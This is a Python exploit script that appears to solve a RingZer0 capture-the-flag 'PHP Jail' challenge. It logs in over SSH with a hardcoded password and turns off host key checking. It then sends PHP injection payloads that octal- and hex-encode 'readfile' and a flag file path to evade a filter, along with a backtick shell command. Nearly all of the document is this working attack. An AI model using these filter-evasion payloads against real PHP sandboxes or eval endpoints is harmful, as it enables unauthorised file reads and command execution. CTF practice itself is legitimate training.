#!/usr/bin/env python3
import os
import pty
import re
import select
import sys
import time

HOST = "challenges.ringzer0ctf.com"
PORT = 10224
USER = "level2"
PASSWORD = "FLAG-sW66QEY4y6724723c7w1i0oMt179E75y"
FLAG_RE = re.compile(r"FLAG-[A-Za-z0-9_{}@!#$%^&*().,+=:/?<>~-]+")


def read_until(fd, needles, timeout=12):
    end = time.time() + timeout
    buf = b""
    while time.time() < end:
        r, _, _ = select.select([fd], [], [], 0.2)
        if not r:
            continue
        chunk = os.read(fd, 8192)
        if not chunk:
            break
        buf += chunk
        text = buf.decode("utf-8", "replace")
        if any(n in text for n in needles):
            return text
    return buf.decode("utf-8", "replace")


def send(fd, line):
    os.write(fd, (line + "\r").encode())


def run(payloads):
    cmd = [
        "ssh", "-o", "StrictHostKeyChecking=no", "-o", "UserKnownHostsFile=/dev/null",
        "-o", "PreferredAuthentications=password", "-p", str(PORT), f"{USER}@{HOST}",
    ]
    pid, master = pty.fork()
    if pid == 0:
        os.execvp(cmd[0], cmd)
    try:
        text = read_until(master, ["password:", "yes/no"], 20)
        if "yes/no" in text:
            send(master, "yes")
            text += read_until(master, ["password:"], 10)
        send(master, PASSWORD)
        banner = read_until(master, ["Your input:"], 20)
        print("BANNER_OK", "PHP Jail Level 2" in banner)
        for name, payload in payloads:
            print(f"=== {name} ===")
            print(payload)
            send(master, payload)
            out = read_until(master, ["Your input:"], 8)
            print(out)
            m = FLAG_RE.search(out)
            if m:
                print("FLAG", m.group(0))
                return 0
        send(master, "exit")
    finally:
        try:
            os.kill(pid, 15)
        except ProcessLookupError:
            pass
    return 1


def octal(s):
    return "".join(f"\\{ord(ch):03o}" for ch in s)


def hexx(s):
    return "".join(f"\\x{ord(ch):02x}" for ch in s)


if __name__ == "__main__":
    func_o = octal("readfile")
    path_o = octal("/home/level2/flag.txt")
    func_x = hexx("readfile")
    path_x = hexx("/home/level2/flag.txt")
    payloads = [
        ("double-octal-raw", f'$f="{func_o}";$f("{path_o}");'),
        ("single-quoted-shell-double-octal", f'\\\'$f="{func_o}";$f("{path_o}");\\\''),
        ("double-quoted-shell-double-octal", f'\\"$f=\\\\\\"{func_o}\\\\\\";$f(\\\\\\"{path_o}\\\\\\");\\"'),
        ("double-hex-raw", f'$f="{func_x}";$f("{path_x}");'),
        ("single-quoted-shell-double-hex", f'\\\'$f="{func_x}";$f("{path_x}");\\\''),
        ("php-variable-function-print", 'echo `pwd`;'),
    ]
    sys.exit(run(payloads))
